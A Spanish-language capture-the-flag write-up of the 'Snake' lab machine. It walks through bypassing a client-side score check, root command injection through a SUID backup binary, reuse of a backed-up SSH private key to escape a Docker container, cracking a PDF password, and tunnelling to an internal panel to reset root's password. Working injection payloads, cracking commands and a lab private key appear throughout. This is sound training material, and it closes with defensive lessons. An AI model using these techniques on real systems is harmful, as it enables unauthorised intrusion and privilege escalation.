---
title: "Snake - TheHackerLabs - Linux"
date: 2026-12-11
tags:
  - web
  - javascript
  - SUID
  - docker
---

## TL;DR

El reto expone un juego de Snake con un premio validado solo en el navegador. Extraemos credenciales con XOR y entramos a un contenedor Docker por SSH. Escalamos a root con inyección de comandos en un binario SUID (`snakectl`). Desde root, encontramos una clave SSH que nos saca del contenedor hacia el host real. Ahí, un PDF cifrado revela una credencial para un panel web interno. Ese panel permite cambiar la contraseña de root sin pedir la actual, lo que entrega el acceso final.

## Reconocimiento

Comenzamos con el reconocimiento automático con nuestra herramienta **Auto-Recon**. 

```bash

██  ██ ▄▄▄  ▄▄▄▄  ▄▄ ▄▄ ▄▄▄▄▄     ▄▄▄▄  ▄▄▄▄ ▄▄▄▄▄  ▄▄▄▄ 
 ▀██▀ ██▀██ ██▄█▄ ██▄██ ██▄▄     ██▀▀▀ ███▄▄ ██▄▄  ██▀▀▀ 
  ██  ▀███▀ ██ ██  ▀█▀  ██▄▄▄ ▄  ▀████ ▄▄██▀ ██▄▄▄ ▀████  v2.0 (Python)
======================================================================
 Auto-Recon | Multi-escaneo automático para laboratorios de Pentesting
======================================================================

Nombre del directorio de trabajo: snake
[*] El directorio actual de trabajo es: /home/yorve/Desktop/snake

Ingresa la IP del objetivo: 172.16.136.130
[*] Verificando estado del host...
[+] Host activo. Iniciando escaneo de puertos...

Starting Nmap 7.991 ( https://nmap.org ) at 2026-12-10 17:03 -0600
Nmap scan report for 172.16.136.130
Host is up (0.00054s latency).
Not shown: 65532 closed tcp ports (reset)
PORT     STATE SERVICE
22/tcp   open  ssh
80/tcp   open  http
2222/tcp open  EtherNetIP-1
MAC Address: 00:0C:29:88:92:41 (VMware)

Nmap done: 1 IP address (1 host up) scanned in 1.93 seconds
[+] Puertos detectados: 22,80,2222
[*] Ejecutando escaneo profundo de servicios...
Starting Nmap 7.991 ( https://nmap.org ) at 2026-12-10 17:03 -0600
Nmap scan report for 172.16.136.130
Host is up (0.00041s latency).

PORT     STATE SERVICE VERSION
22/tcp   open  ssh     OpenSSH 10.2p1 Ubuntu 2ubuntu3.6 (Ubuntu Linux; protocol 2.0)
80/tcp   open  http    nginx 1.28.3 (Ubuntu)
|_http-server-header: nginx/1.28.3 (Ubuntu)
|_http-title: SNAKE :: thl arcade
2222/tcp open  ssh     OpenSSH 9.6p1 Ubuntu 3ubuntu13.20 (Ubuntu Linux; protocol 2.0)
| ssh-hostkey: 
|_  256 35:ae:5d:50:32:a8:52:99:6e:75:d0:89:df:be:bd:c7 (ED25519)
MAC Address: 00:0C:29:88:92:41 (VMware)
Service Info: OS: Linux; CPE: cpe:/o:linux:linux_kernel

Service detection performed. Please report any incorrect results at https://nmap.org/submit/ .
Nmap done: 1 IP address (1 host up) scanned in 7.38 seconds

[+] Servicio Web detectado en http://172.16.136.130
[*] Ejecutando WhatWeb...
http://172.16.136.130 [200 OK] Country[RESERVED][ZZ], HTML5, HTTPServer[Ubuntu Linux][nginx/1.28.3 (Ubuntu)], IP[172.16.136.130], Script, Title[SNAKE :: thl arcade], UncommonHeaders[x-content-type-options], X-Frame-Options[SAMEORIGIN], nginx[1.28.3]
[*] Ejecutando Nikto...
- Nikto v2.6.1
---------------------------------------------------------------------------
+ Target IP:          172.16.136.130
+ Target Hostname:    172.16.136.130
+ Target Port:        80
+ Platform:           Unknown
+ Start Time:         2026-12-10 17:03:21 (GMT-6)
---------------------------------------------------------------------------
+ Server: nginx/1.28.3 (Ubuntu)
+ ERROR: Failed to check for updates: 
+ No CGI Directories found (use '-C all' to force check all possible dirs). CGI tests skipped.
+ [600575] nginx/1.28.3 appears to be outdated (current is at least 1.31.3).
+ [013587] /: Suggested security header missing: referrer-policy. See: https://developer.mozilla.org/en-US/docs/Web/HTTP/Headers/Referrer-Policy
+ [013587] /: Suggested security header missing: content-security-policy. See: https://developer.mozilla.org/en-US/docs/Web/HTTP/CSP
+ [013587] /: Suggested security header missing: strict-transport-security. See: https://developer.mozilla.org/en-US/docs/Web/HTTP/Headers/Strict-Transport-Security
+ [013587] /: Suggested security header missing: permissions-policy. See: https://developer.mozilla.org/en-US/docs/Web/HTTP/Headers/Permissions-Policy
+ 8227 requests: 0 errors and 5 items reported on the remote host
+ End Time:           2026-12-10 17:03:35 (GMT-6) (14 seconds)
---------------------------------------------------------------------------
+ 1 host(s) tested
[*] Escaneando directorios con Gobuster...
===============================================================
Gobuster v3.8.2
by OJ Reeves (@TheColonial) & Christian Mehlmauer (@firefart)
===============================================================
[+] Url:                     http://172.16.136.130
[+] Method:                  GET
[+] Threads:                 40
[+] Wordlist:                /usr/share/wordlists/dirb/common.txt
[+] Negative Status codes:   404
[+] User Agent:              gobuster/3.8.2
[+] Extensions:              php,txt,html
[+] Timeout:                 10s
===============================================================
Starting gobuster in directory enumeration mode
===============================================================

assets               (Status: 301) [Size: 178] [--> http://172.16.136.130/assets/]
index.html           (Status: 200) [Size: 2179]
index.html           (Status: 200) [Size: 2179]
Progress: 18452 / 18452 (100.00%)
===============================================================
Finished
===============================================================

[✔] ¡Escaneo completado exitosamente! Resultados guardados en /home/yorve/Desktop/snake

```

## Enumeración

Este escaneo nos encuentra  los servicio ssh (22), http (80), y EtherNetIP-1 en el puerto 2222. Al ingrear al servicio web, nos encontramos con un juego de snake en el navegador. Aquí tenemos algunos datos que podrían ser útiles:

Primero el dominio **snake.thl** que lo agregaremos a nuestro archivo */etc/hosts*.
Segundo, una serie de posibles usuarios
tercero, una premio que se desbloquea al llegar a los 1000 puntos.

![[Pasted image 20261210205652.png]]

Al inspeccionar la página, vemos que el script del juego está en la ruta */assets/game.js* y que esta escrito en **javascript**

```bash
</main>

    <footer>snake arcade &middot; hecho con cariño y javascript &middot; v1.4</footer>
  </div>
  <script src="assets/game.js"></script>
</body>
</html>
```

Al revisar el código nos encontramos con esto:

``` javascript
 /* premio de temporada (codificado) */
  var PRIZE_B64 = "AXEHegoIHxcTFXoeH3oOHxcKFQgbHht6Hh8JGBYVCw8fGx4VUHp6enp3d3d3d3d3d3d3d3d3d3d3d3d3d3d3d3d3d3d3d3d3d3d3d1B6enp6LykvOygzNXp6YHo0NTIyamhoUHp6enoqOykpLTUoPnpgejApOWM1bWNiCzULDFBQenp6eikpMno0NTIyamhoGmtqdGp0aHRrbmp6dyp6aGhoaFB6enp6cjV6Ljs3ODM/NGB6KSkyejQ1MjJqaGgaKTQ7MT90LjI2encqemhoaGhzUFB6enp6CT8oLDM+NSh6Pj96Ki80Li87OTM1ND8pej4/Nno7KDk7Pj90ehQ1ejY1ejk1Nyo7KC47KXQ=";
  var PRIZE_K = 0x5a;
```

y una función muy importante.

```javascript 
 function checkWin() {
    if (state.won) return;
    if (state.score < WIN_SCORE) return;
    state.won = true;
    state.playing = false;
    reveal();
  }

  function reveal() {
    var raw = atob(PRIZE_B64);
    var out = "";
    for (var i = 0; i < raw.length; i++) {
      out += String.fromCharCode(raw.charCodeAt(i) ^ PRIZE_K);
    }
    prizeEl.classList.remove("locked");
    prizeEl.classList.add("unlocked");
    prizeEl.textContent = out;
    statusEl.textContent = "premio";
    statusEl.classList.remove("warn");
```

la función `checkWin()`, compara `state.score` con `WIN_SCORE` (1000 puntos), esta comparación la hace en el navegador y no en el servidor. Si el puntaje llega a la meta, llama la función `reveal()`.

## Explotación

En el depurador del navegador, vemos que existen funciones de estado:

```javascript
var state = {
    score: 0,
    best: parseInt(localStorage.getItem("snake.best") || "0", 10),
    playing: false,
    over: false,
    won: false,
    tick: 0,
    speed: 140
  };
```

y que `window.SNAKE = state;` es el objeto global del navegador. 

**`window`**  
Es el objeto global del navegador. Todo lo que pones ahí es accesible desde cualquier parte de la página, incluida la consola.

**`SNAKE`**  
Es el nombre que el programador eligió. Es una propiedad nueva dentro de `window`. Podría llamarse `window.CUALQUIERCOSA`.

**`= state`**  
Asigna el objeto `state` a esa propiedad. `state` es la variable interna que ya vimos antes en el código.

**Lo importante:** en JavaScript, los objetos no se copian al asignarlos. Se copia la referencia (la dirección en memoria).

Por eso `window.SNAKE` y `state` son **el mismo objeto**, no dos copias separadas. Si cambiamos uno, cambiamos el otro. 

Entonces si cambiamos manualmente el estado de `score` de 0 a 1000, deberíamos ganar sin jugar..

![[Pasted image 20261210212658.png]]

y magia.. desde la terminal del navegador, cambiamos el valor de score para dejarlo en 1000 pts y desbloquear el premio.

Tenemos las credenciales de un usuario y el modo de acceso al servidor mediante el puerto 2222.

Ingresamos a él, y al listar archivos nos encontramos con una nota y la flag de usuario 

```bash 
nohh022@snake-jail:~$ cat notas.txt user.txt 
notas de mantenimiento - nohh022
--------------------------------

[x] reiniciar el servicio de puntuaciones (systemctl restart arcade)  -> hecho
[x] rotar el log de /var/backups
[ ] revisar snakectl con el equipo de seguridad

    Me dicen que el binario de backups (/usr/local/bin/snakectl) sigue
    sin parchear. Tiene la CVE-2026-123158: al parecer se puede colar
    cualquier comando a traves del parametro del directorio y el binario
    corre como root (SUID). Nadie lo ha mirado todavia...

    Y ojo: el sobre de recuperacion del servidor REAL (el de fuera del
    contenedor) vive en /root de esta maquina, pero ese directorio solo
    lo lee root. Si algun dia hay que sacar la maquina del contenedor,
    ese es el camino.

[ ] cambiar la contrasena del panel interno (me la seco el cafe)
THL{FLAG-OCULTA}

```

*La nota menciona una CVE ficticia, propia del escenario del laboratorio. El fallo real detrás de esa pista es inyección de comandos, explicado a continuación.

### Acerca de la vulnerabilidad

El binario `/usr/local/bin/snakectl` tiene el bit SUID activo, así que corre siempre como root, sin importar qué usuario lo ejecute.

Su único uso documentado es `snakectl backup <directorio>`. Internamente, el programa arma un comando de shell usando ese directorio tal cual lo recibe, sin filtrar caracteres especiales.

Esto permite **inyección de comandos**: si el parámetro incluye un `;`, la shell interpreta todo lo que viene después como un comando nuevo, separado del original.

```bash
snakectl backup ';id'
```

Aquí, `tar` intenta respaldar un directorio inexistente (y falla), pero el `;id` ya quedó separado como su propio comando. Como `snakectl` corre con permisos de root (por el SUID), ese segundo comando también corre como root.

El mismo principio permite abrir una shell completa con privilegios de root:
```bash
snakectl backup ';/bin/bash -p'
```

Seguimos con los datos de la nota:

Verificamos si existe el binario nombrado y efectivamente tenemos el SUID de root

```bash
nohh022@snake-jail:~$ ls -l /usr/local/bin/snakectl
-rwsr-xr-x 1 root root 16368 Nov 10 13:34 /usr/local/bin/snakectl
```

Ejecutamos el binario y probamos la inyección de comandos:

```bash
nohh022@snake-jail:~$ /usr/local/bin/snakectl
snakectl 1.4 - gestor de backups
uso: snakectl backup <directorio>
nohh022@snake-jail:~$ /usr/local/bin/snakectl backup id
[-] el backup ha fallado
nohh022@snake-jail:~$ /usr/local/bin/snakectl backup 'id'
[-] el backup ha fallado
nohh022@snake-jail:~$ /usr/local/bin/snakectl backup ';id'
tar: Cowardly refusing to create an empty archive
Try 'tar --help' or 'tar --usage' for more information.
uid=0(root) gid=0(root) groups=0(root),1001(nohh022)
[+] backup completado en /var/backups/
nohh022@snake-jail:~$ 
```

tenemos el método de inyección de comandos, probamos con otro para confirmar

```bash
nohh022@snake-jail:~$ /usr/local/bin/snakectl backup ';whoami'
tar: Cowardly refusing to create an empty archive
Try 'tar --help' or 'tar --usage' for more information.
root
[+] backup completado en /var/backups/
```

Sabemos que este binario se ejecuta como usuario root gracias al SUID, nuestro siguiente paso será abrir una terminal aprovechando los permisos heredados

## Escalada de Privilegios

```bash
nohh022@snake-jail:~$ /usr/local/bin/snakectl backup ';/bin/bash -p'
tar: Cowardly refusing to create an empty archive
Try 'tar --help' or 'tar --usage' for more information.
whoami
root
```

Ya estamos dentro del servidor como usuario root. 

Luego de navegar por los directorios en durante mucho tiempo.. encontramos algo que siempre estuvo a la vista..



```bash
ls -la
total 32
drwx------ 1 root root 4096 Dec 11 00:46 .
drwxr-xr-x 1 root root 4096 Dec 11 01:15 ..
lrwxrwxrwx 1 root root    9 Nov 10 13:34 .bash_history -> /dev/null
-rw-r--r-- 1 root root 3106 Apr 22  2024 .bashrc
-rw-r--r-- 1 root root  161 Apr 22  2024 .profile
drwx------ 2 root root 4096 Dec 11 01:32 .ssh
drwx------ 1 root root 4096 Nov 10 13:32 .ssh_backup
-rw-r--r-- 1 root root  415 Nov 10 14:19 LEEME.txt
ls .ssh_backup             
dherediat_id_rsa.b64
cat .ssh_backup/*
LS0tLS1CRUdJTiBPUEVOU1NIIFBSSVZBVEUgS0VZLS0tLS0KYjNCbGJuTnphQzFyWlhrdGRqRUFBQUFBQkc1dmJtVUFBQUFFYm05dVpRQUFBQUFBQUFBQkFBQUFNd0FBQUF0emMyZ3RaVwpReU5UVXhPUUFBQUNDOTFlUlFXVE80cTBWUWh1b2gyQzJoKzAycUNTOUJPSTJrNDliN291d2MxUUFBQUppQkZ5a3BnUmNwCktRQUFBQXR6YzJndFpXUXlOVFV4T1FBQUFDQzkxZVJRV1RPNHEwVlFodW9oMkMyaCswMnFDUzlCT0kyazQ5YjdvdXdjMVEKQUFBRUNqbGQrMXdOd2JNaVRwTk96K2I4QXdvMUZOTVZDbzRZejVRSXVhZFFsRFM3M1Y1RkJaTTdpclJWQ0c2aUhZTGFINwpUYW9KTDBFNGphVGoxdnVpN0J6VkFBQUFFMlJvWlhKbFpHbGhkRUJ6Ym1GclpTNTBhR3dCQWc9PQotLS0tLUVORCBPUEVOU1NIIFBSSVZBVEUgS0VZLS0tLS0K
```

dentro del directorio *.ssh_backup*, tenemos una clave rsa de un usuario llamado *dherediat*. 

```bash
mkdir -p /temp/clave
echo 'LS0tLS1CRUdJTiBPUEVOU1NIIFBSSVZBVEUgS0VZLS0tLS0KYjNCbGJuTnphQzFyWlhrdGRqRUFBQUFBQkc1dmJtVUFBQUFFYm05dVpRQUFBQUFBQUFBQkFBQUFNd0FBQUF0emMyZ3RaVwpReU5UVXhPUUFBQUNDOTFlUlFXVE80cTBWUWh1b2gyQzJoKzAycUNTOUJPSTJrNDliN291d2MxUUFBQUppQkZ5a3BnUmNwCktRQUFBQXR6YzJndFpXUXlOVFV4T1FBQUFDQzkxZVJRV1RPNHEwVlFodW9oMkMyaCswMnFDUzlCT0kyazQ5YjdvdXdjMVEKQUFBRUNqbGQrMXdOd2JNaVRwTk96K2I4QXdvMUZOTVZDbzRZejVRSXVhZFFsRFM3M1Y1RkJaTTdpclJWQ0c2aUhZTGFINwpUYW9KTDBFNGphVGoxdnVpN0J6VkFBQUFFMlJvWlhKbFpHbGhkRUJ6Ym1GclpTNTBhR3dCQWc9PQotLS0tLUVORCBPUEVOU1NIIFBSSVZBVEUgS0VZLS0tLS0K' | base64 -d > /temp/clave/id_ed25519
chmod 600 /temp/clave/id_ed25519
cat /temp/clave/id_ed25519
```

procedemos a crear una clave e iniciar sesión con este usuario y su clave rsa

```bash
ssh -i /temp/clave/id_ed25519 dherediat@172.17.0.1
```

y obtenemos acceso con este usuario

```bash
ssh -i /temp/clave/id_ed25519 dherediat@172.17.0.1
Welcome to Ubuntu 26.04.1 LTS (GNU/Linux 7.0.0-38-generic x86_64)

 * Documentation:  https://docs.ubuntu.com
 * Management:     https://landscape.canonical.com
 * Support:        https://ubuntu.com/pro

 System information as of Fri Dec 11 01:38:26 AM UTC 2026

  System load:  0.0                Processes:              206
  Usage of /:   21.0% of 19.51GB   Users logged in:        0
  Memory usage: 12%                IPv4 address for ens32: 172.16.136.130
  Swap usage:   0%

 * Canonical Workshop gives developers fast, composable, reproducible, and
   secure developer environments that are perfect for agentic workflows.

   https://ubuntu.com/workshop

Expanded Security Maintenance for Applications is not enabled.

82 updates can be applied immediately.
55 of these updates are standard security updates.
To see these additional updates run: apt list --upgradable

Enable ESM Apps to receive additional future security updates.
See https://ubuntu.com/esm or run: sudo pro status


The list of available updates is more than a week old.
To check for new updates run: sudo apt update

[+] Creador: Mikisbd
[+] Nombre: Snake
[+] IP: \4
Last login: Fri Dec 11 01:32:07 2026 from 172.17.0.2
dherediat@SNAKE:~$       
```

Al listar los archivos del usuario `dherediat`, encontramos un PDF:

```bash
dherediat@SNAKE:~$ ls
pisha.pdf
```

Al revisar el tipo de archivo, confirmamos que es un PDF protegido con contraseña:

```bash
dherediat@SNAKE:~$ file pisha.pdf
pisha.pdf: PDF document, version 1.7, 1 page(s)
```

Para descifrarlo, extraemos su hash con `pdf2john` y lo atacamos con un diccionario:

```bash
python3 /usr/share/john/pdf2john.py pisha.pdf > pisha.hash
john --wordlist=/usr/share/wordlists/rockyou.txt pisha.hash
john --show pisha.hash
```

```bash
pisha1.pdf:snickers
1 password hash cracked, 0 left
```

Con la contraseña `snickers`, abrimos el PDF y extraemos su contenido:

```bash
qpdf --password=snickers --decrypt pisha1.pdf pisha_abierto.pdf
pdftotext -upw snickers -layout pisha1.pdf -
```

El PDF revela una credencial:

```
dherediat:Sn4ke_Adm1n!fFU1
```

Luego que no encontráramos información de la manera habitual, procedemos a listar en profundidad el servidor. Para esto listamos los servicios que corren en el servidor que no podemos verificar con nmap

```bash
dherediat@SNAKE:~$ ss -lnt
State    Recv-Q   Send-Q   Local Address:Port      Peer Address:Port
LISTEN   0        4096     127.0.0.1:41505         0.0.0.0:*
LISTEN   0        4096     0.0.0.0:2222            0.0.0.0:*
LISTEN   0        511      0.0.0.0:80              0.0.0.0:*
LISTEN   0        4096     127.0.0.54:53           0.0.0.0:*
LISTEN   0        4096     0.0.0.0:22              0.0.0.0:*
LISTEN   0        4096     127.0.0.53%lo:53        0.0.0.0:*
LISTEN   0        5        127.0.0.1:8080          0.0.0.0:*
LISTEN   0        4096     [::]:2222               [::]:*
LISTEN   0        511      [::]:80                 [::]:*
LISTEN   0        4096     [::]:22                 [::]:*
```

El comando `ss -lnt` nos muestra todos los puertos donde "algo" escucha (esperando conexiones)

Esta salida nos muestra este puerto 

```bash
LISTEN   0   5   127.0.0.1:8080   0.0.0.0:*
```

Ya sabemos que el existe un servicio corriendo bajo el puerto 8080, con la herramienta `curl` haremos un llamado para verficar.

```bash
dherediat@SNAKE:~$ curl -i http://127.0.0.1:8080/
HTTP/1.0 200 OK
Server: GCC/1.2 
Date: Fri, 11 Dec 2026 20:11:03 GMT
Content-Type: text/html; charset=utf-8
Content-Length: 2442

<!DOCTYPE html>
<html lang="es"><head><meta charset="utf-8">
<title>GCC :: gestor de contrasenas</title>
<style>
 :root { --bg:#0b0d12; --panel:#131722; --line:#232a3a; --acc:#6ba8ff; --txt:#c9d3e6; --muted:#78849a; }
 * { box-sizing:border-box; }
 body { margin:0; min-height:100vh; display:flex; align-items:center; justify-content:center;
        background:radial-gradient(circle at 50% 0%,#101828,#070910 70%);
        color:var(--txt); font-family:"DejaVu Sans Mono",ui-monospace,monospace; font-size:14px; }
 .card { width:430px; background:var(--panel); border:1px solid var(--line);
          border-radius:10px; padding:26px 26px 20px; box-shadow:0 20px 60px rgba(0,0,0,.55); }
 h1 { margin:0; font-size:22px; letter-spacing:3px; color:var(--acc); }
 .sub { color:var(--muted); font-size:11.5px; margin:6px 0 20px; letter-spacing:.5px; }
 label { display:block; font-size:11px; color:var(--muted); letter-spacing:1px;
          text-transform:uppercase; margin:0 0 5px; }
 input, select { width:100%; padding:9px 11px; margin-bottom:14px; background:#0d111a;
                  border:1px solid var(--line); border-radius:6px; color:var(--txt); font:inherit; }
 input:focus, select:focus { outline:none; border-color:var(--acc); }
 button { width:100%; padding:10px; background:#1d3f6d; color:#dce9ff; border:1px solid #2c5f9e;
           border-radius:6px; font:inherit; font-weight:600; letter-spacing:1px; cursor:pointer; }
 button:hover { background:#255089; }
 .msg { padding:9px 11px; border-radius:6px; font-size:12px; margin-bottom:16px; white-space:pre-wrap; }
 .ok { background:#0e2117; border:1px solid #1f5c3c; color:#7be0a8; }
 .err { background:#2a1114; border:1px solid #6d2430; color:#ff9aa6; }
 .foot { margin-top:16px; padding-top:12px; border-top:1px solid #1b2231;
          color:#4f5a6e; font-size:11px; line-height:1.5; }
 a { color:var(--muted); font-size:11px; }
</style></head><body><div class="card">
    <h1>GCC</h1>
    <p class="sub">gestor de cambio de contrasenas &middot; acceso interno</p>
    
    <form method="post" action="/login">
      <label>usuario</label>
      <input name="user" autofocus autocomplete="off">
      <label>contrasena</label>
      <input name="password" type="password">
      <button>entrar</button>
    </form>
    <p class="foot">Servicio local del servidor snake.thl.<br>
    Acceso solo desde loopback. Las operaciones quedan registradas.</p>
    </div></body></html>dherediat@SNAKE:~$ 

```

Como sabemos que podemos conectarnos a gcc solo dentro del servidor, vamos a crear un túnel ssh hacia nuestra máquina para poder ver de forma visual el gestor de cambios de contraseña. También podría hacerse por medio de `curl` y las cookies, pero esta vez lo haremos de este modo.

```bash
ssh -N -o ExitOnForwardFailure=yes \
  -R 127.0.0.1:18080:127.0.0.1:8080 \
  yorve@172.16.136.128
```

`-N` : no abre una shell interactiva, Solo mantiene el túnel ssh
`-o ExitOnForwardFailure=yes`: Si el túnel falla al crearse, cierra la conexión de inmediato, así no se queda colgado sin saber si funcionó o no.
`-R 127.0.0.1:18080:127.0.0.1:8080`: `-R` (remote): nuestra máquina -- abre el puerto --> en el lado REMOTO el trafico viaja hacia nosotros.
`yorve@172.16.136.128`: es el destino del túnel.

Solo nos queda entrar a `http://127.0.0.1:18080/panel` desde nuestro navegador y tendremos acceso al panel GCC

![[Pasted image 20261211173238.png]]

ponemos las credenciales del usuario `dherediat` 

![[Pasted image 20261211174225.png]]

y podemos cambiar la contraseña del usuario root

![[Pasted image 20261211174409.png]]

Ya que tenemos una nueva contraseña para root, cancelamos el tunel ssh, y desde la sesión de `dherediat` usamos `su -` y ponemos la nueva contraseña de root. Con esto ya ganamos el acceso con este usuario.

```BASH
dherediat@SNAKE:~$ su -
Password: 
root@SNAKE:~# ls
root.txt  snap  vboxpostinstall.sh
root@SNAKE:~# 
```

## Lecciones Aprendidas

- **Saneamiento en aplicaciones web:** nunca confíes en validaciones hechas solo en el navegador (puntaje del juego). Toda lógica sensible debe verificarse en el servidor.
- **Gestión de credenciales y contraseñas:** una clave privada SSH respaldada sin cifrar (`.ssh_backup`) permitió pivotar fuera del contenedor. Los respaldos de claves deben protegerse igual que las claves activas.
- **Principio de menor privilegio:** un binario SUID sin sanear su entrada (`snakectl`) convirtió una tarea simple de backup en una vía directa a root. Un panel interno sin validar la contraseña actual (GCC) permitió escalar privilegios con solo tener cualquier cuenta válida.

## Herramientas Usadas
- `nmap`
- `whatweb`
- `nikto`
- `gobuster`
- Consola del navegador (DevTools)
- Python (fuerza bruta de XOR)
- `ssh` / `scp`
- `john` (John the Ripper) + `pdf2john`
- `qpdf` / `pdftotext`
- `curl`
